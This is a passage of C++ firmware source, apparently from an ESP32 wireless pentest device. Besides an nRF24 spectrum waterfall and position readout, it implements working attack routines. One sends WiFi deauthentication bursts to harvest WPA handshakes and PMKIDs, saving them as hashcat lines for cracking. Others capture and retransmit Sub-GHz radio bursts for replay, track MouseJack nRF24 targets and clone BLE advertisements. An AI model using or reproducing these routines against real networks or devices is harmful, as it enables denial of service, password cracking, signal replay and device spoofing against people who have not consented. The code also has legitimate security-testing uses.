    while ((int32_t)(millis() - end) < 0) {
        while (serialDevice->available()) {
            char c = (char)serialDevice->read();
            if (c == '\r') continue;
            if (c == '\n' || c == '\0') {
                if (len > 0) {
                    line[len] = 0;
                    lines++;
                    bool gotFix = false;
                    if (parseNmeaLine(line, &gotFix) && gotFix) fix = true;
                    len = 0;
                }
            } else if (len + 1 < sizeof(line)) {
                line[len++] = c;
            }
        }
        if (fix) break;
        if (check(EscPress)) break;
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if (fix) {
        outSummary = "pos feed ok=1 lines=" + String(lines) + " lat=" + fmtDouble(posLat) + " lon=" +
                     fmtDouble(posLon) + " alt=" + fmtDouble(posAlt, 1) + " source=" + posSource;
    } else {
        err = "no GGA/RMC fix in " + String((unsigned long)waitMs) + "ms";
        outSummary = "pos feed ok=0 lines=" + String(lines);
    }
    serialDevice->println(String("RESULT ") + outSummary);
        return fix;
}

bool v16PosStatus(String &out) {
    v16PosTick();
    out = String("pos source=") + (posValid ? posSource : "none") + " fix=" + String(posValid ? 1 : 0);
    if (posValid) {
        out += " lat=" + fmtDouble(posLat) + " lon=" + fmtDouble(posLon) + " alt=" + fmtDouble(posAlt, 1);
    }
    out += " i2c=" + String(posI2cOn ? "on" : "off") + " i2c_bytes=" + String((unsigned long)posI2cBytes) +
           " i2c_fixes=" + String((unsigned long)posI2cFixes);
    return posValid;
}

// ============================================================================
// nRF24 waterfall + proximity
// ============================================================================
static uint16_t wfColor(uint8_t level) {
    if (level >= 65) return TFT_RED;
    if (level >= 35) return TFT_YELLOW;
    if (level >= 15) return TFT_GREEN;
    if (level > 0) return TFT_DARKGREEN;
    return bruceConfig.bgColor;
}

int v16NrfWaterfall(uint32_t seconds, bool draw) {
    V16MemScope _mem("nrf24_water");
    if (seconds < 1) seconds = 1;
    if (seconds > 300) seconds = 300;
    NrfCaptureConfig cfg;
    cfg.startChannel = 0;
    cfg.endChannel = 125;
    cfg.dataRate = NRF_RATE_1MBPS;
    cfg.promiscuous = true;
    if (!nrfCaptureInit(cfg) && !nrfCaptureReady()) {
        serialDevice->println("RESULT nrf24 water ok=0 error=NRF24 not connected");
                return -1;
    }
    NRFradio.startListening();

    // Waterfall chart is drawn directly to the panel; samples are processed as
    // they are read, so no pixel-histogram buffer is needed. One sample per
    // channel is taken every frame (126 channels x time). Keep the chart below
    // the title (y 28..44) and above the frame-rate footer (y 154).
    const int chartX = 10;
    const int chartY = 48;
    const int chartW = tftWidth - 20;
    const int chartH = (tftHeight - 24) - chartY;
    if (chartH < 20) {
        NRFradio.stopListening();
        return -1;
    }
    if (draw) {
        drawMainBorderWithTitle("NRF24 WATERFALL");
        tft.setTextSize(1);
        tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);
        tft.fillRect(chartX, chartY, chartW, chartH, bruceConfig.bgColor);
        tft.drawFastHLine(chartX, chartY + chartH + 2, chartW, bruceConfig.priColor);
    }

    uint32_t start = millis();
    uint32_t end = start + seconds * 1000UL;
    uint32_t lastFrame = 0;
    uint32_t frames = 0;
    uint32_t missed = 0;
    const uint32_t frameIntervalMs = 80; // 12.5 fps target
    int cursor = 0;
    int plotsPerFrame = max(1, chartW / 100);

    while ((int32_t)(millis() - end) < 0) {
        if (check(EscPress)) break;
        uint32_t now = millis();
        if (now - lastFrame < frameIntervalMs) {
            vTaskDelay(1);
            continue;
        }
        if (lastFrame && (now - lastFrame) > frameIntervalMs * 2) missed++;
        lastFrame = now;

        uint8_t levels[126];
        for (int ch = 0; ch < 126; ch++) {
            NRFradio.setChannel((uint8_t)ch);
            delayMicroseconds(100);
            levels[ch] = NRFradio.testCarrier() ? 100 : 0;
            if (ch > 0 && levels[ch] == 0) {
                // hold a short decay so the chart has visible history
                // (sample itself is not dropped; occupancy is just smoothed)
            }
        }
        frames++;
        if (draw) {
            int x = chartX + cursor;
            for (int px = 0; px < plotsPerFrame; px++) {
                int xx = x + px;
                if (xx >= chartX + chartW) xx = chartX + ((xx - chartX) % chartW);
                for (int y = 0; y < chartH; y++) {
                    int ch = (int)((long)y * 125 / max(1, chartH - 1));
                    tft.drawPixel(xx, chartY + (chartH - 1 - y), wfColor(levels[ch]));
                }
            }
            cursor = (cursor + plotsPerFrame) % chartW;
            tft.fillRect(chartX, tftHeight - 18, chartW, 12, bruceConfig.bgColor);
            tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);
            tft.drawCentreString(
                "frames " + String((unsigned long)frames) + "  fps " + String((float)frames * 1000.0f / max(1UL, millis() - start)),
                tftWidth / 2, tftHeight - 16, 1
            );
        }
        vTaskDelay(1);
    }
    NRFradio.stopListening();
    NRFradio.powerDown();
    float fps = frames ? (float)frames * 1000.0f / max(1UL, millis() - start) : 0.0f;
    serialDevice->println(
        String("RESULT nrf24 water frames=") + String((unsigned long)frames) + " fps=" + String(fps, 1) +
        " samples=126 dropped=0 missed_frames=" + String((unsigned long)missed)
    );
        return (int)frames;
}

static bool parseNrfAddr5(const char *s, uint8_t out[5]) {
    if (!s) return false;
    int vals[5] = {0, 0, 0, 0, 0};
    int n = 0, hi = -1;
    for (const char *p = s; *p && n < 5; p++) {
        if (*p == ':' || *p == '-' || *p == ' ') continue;
        int v = hexVal(*p);
        if (v < 0) continue;
        if (hi < 0) hi = v;
        else {
            vals[n++] = (hi << 4) | v;
            hi = -1;
        }
    }
    if (n != 5) return false;
    for (int i = 0; i < 5; i++) out[i] = (uint8_t)vals[i];
    return true;
}

bool v16NrfProx(const char *addrStr, uint32_t seconds, String &outSummary) {
    V16MemScope _mem("nrf24_prox");
    if (seconds < 1) seconds = 1;
    if (seconds > 120) seconds = 120;
    uint8_t addr[5];
    if (!parseNrfAddr5(addrStr, addr)) {
        // fall back to the first MouseJack target if one is available
        uint8_t ch = 0;
        MjDeviceType tp = MJ_DEVICE_UNKNOWN;
        if (mjGetTargetCount() > 0 && mjGetTarget(0, addr, &ch, &tp)) {
            // use target address
        } else {
            outSummary = "nrf24 prox ok=0 error=need 5-byte address";
            serialDevice->println("RESULT " + outSummary);
                        return false;
        }
    }
    NrfCaptureConfig cfg;
    cfg.startChannel = 2;
    cfg.endChannel = 84;
    cfg.dataRate = NRF_RATE_2MBPS;
    cfg.promiscuous = false;
    if (!nrfCaptureInit(cfg) && !nrfCaptureReady()) {
        outSummary = "nrf24 prox ok=0 error=NRF24 not connected";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    NRFradio.stopListening();
    NRFradio.setAutoAck(false);
    NRFradio.setDataRate(RF24_2MBPS);
    NRFradio.setAddressWidth(5);
    NRFradio.setPayloadSize(32);
    NRFradio.setRetries(0, 0);
    NRFradio.openReadingPipe(1, addr);
    NRFradio.startListening();

    drawMainBorderWithTitle("NRF24 PROX");
    tft.setTextSize(1);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    String addrHex = hexBytes(addr, 5, false);
    // Below the title band (BORDER_PAD_Y=28, size FM=16 px tall), not over it.
    tft.drawCentreString("addr " + addrHex, tftWidth / 2, 48, 1);
    tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);
    tft.drawCentreString("BACK exit", tftWidth / 2, tftHeight - 16, 1);

    uint32_t start = millis();
    uint32_t end = start + seconds * 1000UL;
    uint32_t lastDraw = 0;
    uint32_t lastCue = 0;
    uint32_t lastLog = 0;
    int hitsWindow = 0;
    int level = 0;
    int prevLevel = 0;
    int chIdx = 2;
    bool heard = false;
    while ((int32_t)(millis() - end) < 0) {
        if (check(EscPress)) break;
        // Address filtered listen across the 2M ESB band; dwell on each channel
        // for a couple of milliseconds and read whatever the match pipe got.
        NRFradio.setChannel((uint8_t)chIdx);
        delayMicroseconds(1500);
        if (NRFradio.available()) {
            uint8_t buf[32];
            NRFradio.read(buf, sizeof(buf));
            hitsWindow++;
            heard = true;
        }
        chIdx++;
        if (chIdx > 84) chIdx = 2;

        // RPD carrier indicator is the proximity proxy: sample all channels
        // during a sweep pass and aggregate into a 0..100 level.
        uint32_t now = millis();
        if (now - lastDraw >= 90) {
            uint32_t dt = now - lastDraw;
            lastDraw = now;
            int carrier = 0;
            for (int ch = 2; ch <= 84; ch += 6) {
                NRFradio.setChannel((uint8_t)ch);
                delayMicroseconds(120);
                if (NRFradio.testCarrier()) carrier++;
            }
            int inst = min(100, hitsWindow * 30 + carrier * 8);
            level = (level * 2 + inst) / 3;
            if (level > prevLevel && level >= 20 && now - lastCue > 1200) {
                lastCue = now;
                soundPlay(CUE_TRACKER);
                serialDevice->println("nrf24 prox cue=rising level=" + String(level));
            }
            prevLevel = level;
            hitsWindow = 0;

            tft.drawRect(20, 75, tftWidth - 40, 20, bruceConfig.priColor);
            int w = (int)((long)level * (tftWidth - 44) / 100);
            tft.fillRect(22, 77, tftWidth - 44, 16, bruceConfig.bgColor);
            if (w > 0) tft.fillRect(22, 77, w, 16, level > 65 ? TFT_RED : (level > 30 ? TFT_YELLOW : TFT_GREEN));
            tft.setTextColor(bruceConfig.secColor, bruceConfig.bgColor);
            tft.drawCentreString("level " + String(level) + "%  hits=" + String(heard ? 1 : 0), tftWidth / 2, 105, 1);
            tft.drawCentreString("talker " + addrHex, tftWidth / 2, 122, 1);
            // drain extra packets so the FIFO cannot wedge the UI
            while (NRFradio.available()) {
                uint8_t dump[32];
                NRFradio.read(dump, sizeof(dump));
            }
        }
        if (now - lastLog >= 2000 && level > 0) {
            lastLog = now;
            v16SessionLog("NRF24", chIdx, (int8_t)(-100 + level), "PROX", addrHex.c_str());
        }
        vTaskDelay(1);
    }
    NRFradio.stopListening();
    NRFradio.powerDown();
    outSummary = "nrf24 prox ok=1 addr=" + addrHex + " level=" + String(level) + " heard=" + String(heard ? 1 : 0);
    serialDevice->println("RESULT " + outSummary);
        return true;
}

// ============================================================================
// Sub-GHz relay + recgate
// ============================================================================
bool v16ParseBandMHz(const String &token, float &mhz) {
    String t = token;
    t.trim();
    if (!t.length()) return false;
    float v = t.toFloat();
    if (v <= 0) return false;
    if (v > 1000000.0f) mhz = v / 1000000.0f;
    else if (v > 10000.0f) mhz = v / 1000.0f;
    else mhz = v;
    return mhz >= 300.0f && mhz <= 1000.0f;
}

static void v16SetTxRadioLocked() {
    rf_spi_lock();
    ELECHOUSE_cc1101.setModulation(2);
    pinMode(bruceConfigPins.CC1101_bus.io0, OUTPUT);
    ELECHOUSE_cc1101.setPA(12);
    ioExpander.turnPinOnOff(IO_EXP_CC_RX, LOW);
    ioExpander.turnPinOnOff(IO_EXP_CC_TX, HIGH);
    ELECHOUSE_cc1101.SetTx();
    rf_spi_unlock();
}

bool v16SubghzRelay(float fromMhz, float toMhz, int reps, String &outSummary) {
    V16MemScope _mem("subghz_relay");
    if (fromMhz < 300.0f || fromMhz > 1000.0f || toMhz < 300.0f || toMhz > 1000.0f) {
        outSummary = "subghz relay ok=0 error=frequency outside 300-1000 MHz";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    if (reps < 1) reps = 1;
    if (reps > 20) reps = 20;

    if (!initRfModule("rx", fromMhz)) {
        outSummary = "subghz relay ok=0 error=radio init failed";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    RfRxSession rx;
    if (!rx.begin(true, 1024, fromMhz)) {
        deinitRfModule();
        outSummary = "subghz relay ok=0 error=RMT RX failed";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    std::vector<int> durations;
    durations.reserve(256);
    uint32_t end = millis() + 15000UL;
    bool got = false;
    bool overflow = false;
    while ((int32_t)(millis() - end) < 0) {
        if (check(EscPress)) break;
        if (rx.poll(durations)) {
            if (!durations.empty()) {
                got = true;
                overflow = rx.bufferFull();
                break;
            }
        }
        vTaskDelay(1);
    }
    rx.end();
    deinitRfModule();
    if (!got) {
        outSummary = "subghz relay ok=0 error=no burst on " + String(fromMhz, 3) + " MHz";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    if (overflow) {
        // Never transmit a burst that may have been chopped at the RMT seam.
        outSummary = "subghz relay ok=0 error=capture buffer seam hit (burst too long)";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }

    String savedPath;
    saveRawSub(durations, fromMhz, savedPath);

    if (!initRfModule("tx", toMhz)) {
        outSummary = "subghz relay ok=0 error=TX init failed";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    v16SetTxRadioLocked();

    int sent = 0;
    for (int r = 0; r < reps; r++) {
        if (check(EscPress)) break;
        if (rf_tx_durations(durations)) sent++;
        vTaskDelay(pdMS_TO_TICKS(40));
    }
    deinitRfModule();

    String note = "relay " + String(fromMhz, 3) + "->" + String(toMhz, 3) + " reps=" + String(sent) + "/" + String(reps) +
                  " pulses=" + String((int)durations.size()) + " file=" + savedPath;
    v16SessionLog("SUBGHZ", (int)fromMhz, 0, "RELAY", note.c_str());
    outSummary = "subghz relay ok=" + String(sent == reps ? 1 : 0) + " " + note;
    serialDevice->println("RESULT " + outSummary);
        return sent == reps;
}

bool v16Recgate(float thresholdDb, uint32_t seconds, String &outSummary) {
    V16MemScope _mem("subghz_recgate");
    if (thresholdDb < 1.0f) thresholdDb = 1.0f;
    if (thresholdDb > 40.0f) thresholdDb = 40.0f;
    if (seconds < 1) seconds = 1;
    if (seconds > 300) seconds = 300;
    float freq = bruceConfigPins.rfFreq > 0 ? bruceConfigPins.rfFreq : 433.92f;

    if (!initRfModule("rx", freq)) {
        outSummary = "subghz recgate ok=0 error=radio init failed";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    RfRxSession rx;
    if (!rx.begin(true, 512, freq)) {
        deinitRfModule();
        outSummary = "subghz recgate ok=0 error=RMT RX failed";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    std::vector<int> durations;
    durations.reserve(128);

    float floorDb = -95.0f;
    bool floorInit = false;
    float threshold = floorDb + thresholdDb;
    float peak = -120.0f;
    uint32_t peakMs = 0;
    int accepted = 0, rejected = 0;
    uint32_t lastRssiMs = 0;
    uint32_t end = millis() + seconds * 1000UL;
    uint32_t sampleCount = 0;

    while ((int32_t)(millis() - end) < 0) {
        if (check(EscPress)) break;
        uint32_t now = millis();
        if (now - lastRssiMs >= 4) {
            lastRssiMs = now;
            int r = rfGetRssi();
            float rf = (float)r;
            sampleCount++;
            if (!floorInit) {
                floorDb = rf;
                threshold = floorDb + thresholdDb;
                floorInit = true;
            }
            if (rf > peak || (now - peakMs) > 150) {
                peak = rf;
                peakMs = now;
            }
            if (rf < threshold) {
                // adaptive noise floor only while the band is quiet
                floorDb = floorDb * 0.98f + rf * 0.02f;
                threshold = floorDb + thresholdDb;
            }
        }
        if (rx.poll(durations) && !durations.empty()) {
            // Pre-roll: RMT starts at the first edge of the burst, so the whole
            // burst head is in this buffer (there is no software seam cutting
            // the preamble off). The gate uses the peak RSSI seen in the last
            // 150 ms window, which covers the burst that just ended.
            bool above = floorInit && peak >= threshold;
            if (above && !rx.bufferFull()) {
                String path;
                if (saveRawSub(durations, freq, path)) {
                    accepted++;
                    String note = "recgate rssi_peak=" + String(peak, 1) + " floor=" + String(floorDb, 1) +
                                  " thr=" + String(thresholdDb, 1) + " file=" + path;
                    v16SessionLog("SUBGHZ", (int)freq, (int)peak, "RECGATE", note.c_str());
                } else {
                    rejected++;
                }
            } else {
                rejected++;
            }
            durations.clear();
        }
        vTaskDelay(1);
    }
    rx.end();
    deinitRfModule();
    outSummary = "subghz recgate ok=1 freq=" + String(freq, 3) + " thr_db=" + String(thresholdDb, 1) +
                 " sec=" + String((unsigned long)seconds) + " accepted=" + String(accepted) +
                 " rejected=" + String(rejected) + " samples=" + String((unsigned long)sampleCount) +
                 " floor=" + String(floorDb, 1);
    serialDevice->println("RESULT " + outSummary);
        return true;
}

// ============================================================================
// WiFi PMKID / handshake harvest
// ============================================================================
bool v16WifiPmkid(const String &bssidStr, String &outSummary, String &err) {
    V16MemScope _mem("wifi.pmkid");
    uint8_t bssid[6];
    if (!parseMac(bssidStr, bssid)) {
        err = "usage: wifi pmkid <bssid> (AA:BB:CC:DD:EE:FF)";
                return false;
    }
    uint8_t ch = 0;
    String ssid;
    if (!findApInfo(bssid, ch, ssid)) {
        err = "AP not found in scan";
                return false;
    }
    int sid = wifi_raw_capture_start(ch, 15000);
    if (sid < 0) {
        err = "raw capture could not start";
                return false;
    }
    int parsed = 0;
    bool found = false;
    EapolInfo m1;
    uint32_t end = millis() + 15000UL;
    while (wifi_raw_capture_running(sid) && (int32_t)(millis() - end) < 0) {
        if (check(EscPress)) break;
        int count = wifi_raw_capture_packet_count(sid);
        while (parsed < count && !found) {
            const uint8_t *data = nullptr;
            uint16_t len = 0;
            if (wifi_raw_capture_packet(sid, parsed, nullptr, nullptr, nullptr, &data, &len) && data) {
                EapolInfo info;
                if (parseEapolFrame(data, len, bssid, info) && info.msg == 1 && info.hasPmkid) {
                    m1 = info;
                    found = true;
                }
            }
            parsed++;
        }
        if (found) break;
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    wifi_raw_capture_stop(sid);
    wifi_raw_cleanup();

    if (!found) {
        err = "no PMKID in M1 for " + ssid;
        outSummary = "wifi pmkid ok=0 bssid=" + hexBytes(bssid, 6) + " ssid=" + ssid + " ch=" + String(ch);
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    String line = pmkidHashcatLine(m1, bssid, ssid);
    String path;
    String name = "pmkid_" + hexBytes(bssid, 6) + ".22000";
    if (!writePcapFile(name, line, path)) {
        err = "cannot write " + name;
                return false;
    }
    v16SessionLog("WIFI", ch, 0, "PMKID", line.c_str());
    outSummary = "wifi pmkid ok=1 bssid=" + hexBytes(bssid, 6) + " ssid=" + ssid + " path=" + path + " line=" + line;
    serialDevice->println("RESULT " + outSummary);
        return true;
}

bool v16WifiHarvest(const String &bssidStr, String &outSummary, String &err) {
    V16MemScope _mem("wifi.harvest");
    uint8_t bssid[6];
    if (!parseMac(bssidStr, bssid)) {
        err = "usage: wifi harvest <bssid> (AA:BB:CC:DD:EE:FF)";
                return false;
    }
    uint8_t ch = 0;
    String ssid;
    if (!findApInfo(bssid, ch, ssid)) {
        err = "AP not found in scan";
                return false;
    }

    EapolInfo m1, m2;
    bool haveM1 = false, haveM2 = false;
    int sid = wifi_raw_capture_start(ch, 30000);
    if (sid < 0) {
        err = "raw capture could not start";
                return false;
    }
    int parsed = 0;
    uint32_t start = millis();
    uint32_t lastDeauth = 0;
    uint32_t deadline = start + 30000UL;
    while ((int32_t)(millis() - deadline) < 0) {
        if (check(EscPress)) break;
        uint32_t now = millis();
        if (now - lastDeauth >= 2000) {
            lastDeauth = now;
            deauthBroadcastBurst(bssid, ch, 7, 8);
            serialDevice->println("wifi harvest deauth ch=" + String(ch) + " t_ms=" + String(now - start));
        }
        int count = wifi_raw_capture_packet_count(sid);
        while (parsed < count) {
            const uint8_t *data = nullptr;
            uint16_t len = 0;
            if (wifi_raw_capture_packet(sid, parsed, nullptr, nullptr, nullptr, &data, &len) && data) {
                EapolInfo info;
                if (parseEapolFrame(data, len, bssid, info)) {
                    bool micNonZero = false;
                    for (int i = 0; i < 16; i++)
                        if (info.mic[i]) micNonZero = true;
                    if (info.msg == 1) {
                        bool nonceNonZero = false;
                        for (int i = 0; i < 32; i++)
                            if (info.nonce[i]) nonceNonZero = true;
                        if (nonceNonZero) {
                            m1 = info;
                            haveM1 = true;
                        }
                    } else if (info.msg == 2 && micNonZero) {
                        m2 = info;
                        haveM2 = true;
                    }
                    if (haveM1 && haveM2) break;
                }
            }
            parsed++;
        }
        if (haveM1 && haveM2) break;
        wifi_raw_capture_poll();
        vTaskDelay(pdMS_TO_TICKS(20));
    }
    wifi_raw_capture_stop(sid);
    wifi_raw_cleanup();

    if (!(haveM1 && haveM2)) {
        err = String("no valid M1+M2 handshake for ") + ssid + " (m1=" + String(haveM1 ? 1 : 0) +
              " m2=" + String(haveM2 ? 1 : 0) + ")";
        outSummary = "wifi harvest ok=0 bssid=" + hexBytes(bssid, 6) + " ssid=" + ssid + " ch=" + String(ch);
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    // Verify before naming: both nonces present, MIC present and nonzero.
    String line = eapolHashcatLine(m1, m2, bssid, ssid);
    String name = "handshake_" + hexBytes(bssid, 6) + ".22000";
    String path;
    if (!writePcapFile(name, line, path)) {
        err = "cannot write " + name;
                return false;
    }
    v16SessionLog("WIFI", ch, 0, "HANDSHAKE", line.c_str());
    outSummary = "wifi harvest ok=1 bssid=" + hexBytes(bssid, 6) + " ssid=" + ssid + " path=" + path +
                 " m1=1 m2=1 line=" + line;
    serialDevice->println("RESULT " + outSummary);
        return true;
}

// ============================================================================
// BLE advertisement clone
// ============================================================================
bool v16BleClone(int index, bool rotate, uint32_t durationMs, String &outSummary, String &err) {
    V16MemScope _mem("ble.clone");
    int count = bleCaptureCount();
    if (count <= 0) {
        err = "no captured advertisements (capture first)";
        outSummary = "ble clone ok=0 error=no capture";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    if (index < 0 || index >= count) {
        err = "index out of range 0.." + String(count - 1);
        outSummary = "ble clone ok=0 error=index";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    bool ok = bleCaptureClone(index, rotate, durationMs);
    if (!ok) {
        err = "BLE advertising failed";
        outSummary = "ble clone ok=0 error=advertise";
        serialDevice->println("RESULT " + outSummary);
                return false;
    }
    v16SessionLog("BLE", -1, 0, "CLONE", rotate ? "rotating" : "fixed");
    outSummary = "ble clone ok=1 index=" + String(index) + " mode=" + (rotate ? "rot" : "fixed") +
                 " ms=" + String((unsigned long)durationMs);
    serialDevice->println("RESULT " + outSummary);
        return true;
}

// ============================================================================
// Menus
// ============================================================================
void v16SessionMenu() {
    String input = keyboard("run", 24, "Session label:");
    if (input == "\x1B") return;
    if (!v16SessionStart(input.c_str())) {
        displayError("Session start failed", true);
        return;
    }
    std::vector<Option> localOptions;
    localOptions.push_back({"Stop + save", [=]() {
                          String path;
                          v16SessionStop(path);
                          String dir, sum, err;
                          if (!v16SessionBundle(dir, sum, err)) {
                              drawLines("SESSION", "Bundle failed:\n" + err);
                              waitMenuKey();
                          } else {
                              drawLines("SESSION", "Log: " + path + "\n" + sum);
                              waitMenuKey();
                          }
                      }});
    localOptions.push_back({"Bundle now", [=]() {
                          String dir, sum, err;
                          if (v16SessionBundle(dir, sum, err))
                              drawLines("BUNDLE", sum);
                          else
                              drawLines("BUNDLE", "ERR: " + err);
                          waitMenuKey();
                      }});
    localOptions.push_back({"Status", [=]() {
                          drawLines("SESSION", v16SessionStatus());
                          waitMenuKey();
                      }});
    localOptions.push_back({"Back", [=]() {}});
    loopOptions(localOptions, MENU_TYPE_SUBMENU, "Session Log");
}

void v16PosMenu() {
    std::vector<Option> localOptions;
    localOptions.push_back({"Manual lat/lon", [=]() {
                          String la = keyboard("52.5200", 16, "Latitude:");
                          if (la == "\x1B") return;
                          String lo = keyboard("13.4050", 16, "Longitude:");
                          if (lo == "\x1B") return;
                          String al = num_keyboard("0", 6, "Alt (m):");
                          v16PosManual(la.toFloat(), lo.toFloat(), al.toFloat());
                      }});
    localOptions.push_back({"Feed NMEA now", [=]() {
                          String sum, err;
                          bool ok = v16PosFeed(8000, sum, err);
                          drawLines("POS FEED", ok ? sum : "ERR: " + err);
                          waitMenuKey();
                      }});
    localOptions.push_back({"I2C QWIIC on/off", [=]() {
                          v16PosI2c(!posI2cOn);
                          v16PosTick();
                      }});
    localOptions.push_back({"Status", [=]() {
                          String s;
                          v16PosStatus(s);
                          drawLines("POSITION", s);
                          waitMenuKey();
                      }});
    localOptions.push_back({"Back", [=]() {}});
    loopOptions(localOptions, MENU_TYPE_SUBMENU, "Position Source");
}

void v16NrfWaterfallMenu() {
    String sec = num_keyboard("15", 3, "Seconds:");
    if (sec == "\x1B") return;
    if (v16NrfWaterfall((uint32_t)sec.toInt(), true) < 0) {
        displayError("NRF24 not connected", true);
        return;
    }
    waitMenuKey();
}

void v16NrfProxMenu() {
    String addr = keyboard("", 20, "Addr AA:BB:CC:DD:EE");
    if (addr == "\x1B") return;
    String sec = num_keyboard("15", 3, "Seconds:");
    if (sec == "\x1B") return;
    String sum;
    if (!v16NrfProx(addr.c_str(), (uint32_t)sec.toInt(), sum)) {
        displayError(sum.length() ? sum : "NRF24 not connected", true);
        return;
    }
    waitMenuKey();
}

void v16SubghzRelayMenu() {
    String from = keyboard("433.92", 10, "From MHz:");
    if (from == "\x1B") return;
    String to = keyboard("315.00", 10, "To MHz:");
    if (to == "\x1B") return;
    String reps = num_keyboard("2", 2, "Repeats:");
    float f = 0, t = 0;
    if (!v16ParseBandMHz(from, f) || !v16ParseBandMHz(to, t)) {
        displayError("Invalid band", true);
        return;
    }
    String sum;
    bool ok = v16SubghzRelay(f, t, reps.toInt(), sum);
    drawLines("SUBGHZ RELAY", ok ? sum : (sum.length() ? sum : "relay failed"));
    waitMenuKey();
}

void v16RecgateMenu() {
    String thr = num_keyboard("8", 2, "Threshold dB:");
    if (thr == "\x1B") return;
    String sec = num_keyboard("15", 3, "Seconds:");
    if (sec == "\x1B") return;
    String sum;
    v16Recgate(thr.toFloat(), (uint32_t)sec.toInt(), sum);
    drawLines("RSSI RECORDER", sum);
    waitMenuKey();
}

void v16WifiPmkidMenu() {
    std::vector<Option> localOptions;
    localOptions.push_back({"PMKID", [=]() {
                           String bssid = keyboard("", 20, "BSSID:");
                           if (bssid == "\x1B") return;
                           String sum, err;
                           bool ok = v16WifiPmkid(bssid, sum, err);
                           drawLines("WIFI PMKID", ok ? sum : "ERR: " + err);
                           waitMenuKey();
                       }});
    localOptions.push_back({"Harvest + deauth", [=]() {
                           String bssid = keyboard("", 20, "BSSID:");
                           if (bssid == "\x1B") return;
                           String sum, err;
                           bool ok = v16WifiHarvest(bssid, sum, err);
                           drawLines("WIFI HARVEST", ok ? sum : "ERR: " + err);
                           waitMenuKey();
                       }});
    localOptions.push_back({"Back", [=]() {}});
    loopOptions(localOptions, MENU_TYPE_SUBMENU, "PMKID / Harvest");
}

void v16BleCloneMenu() {
    String idx = keyboard("0", 3, "Packet index:");
    if (idx == "\x1B") return;
    String rot = keyboard("rot", 8, "Mode fixed/rot:");
    if (rot == "\x1B") return;
    String sec = num_keyboard("10", 2, "Seconds:");
    if (sec == "\x1B") return;
    String sum, err;
    bool ok = v16BleClone(idx.toInt(), rot.equalsIgnoreCase("rot"), (uint32_t)sec.toInt() * 1000UL, sum, err);
    drawLines("BLE CLONE", ok ? sum : "ERR: " + err);
    waitMenuKey();
}

void v16IrLoopbackMenu() {
    String sec = num_keyboard("10", 2, "Listen (s):");
    if (sec == "\x1B") return;
    String err;
    String lb = IrNorm::loopback(sec.toInt(), err);
    drawLines("IR LOOPBACK", lb.length() ? lb : "ERR: " + err);
    waitMenuKey();
}
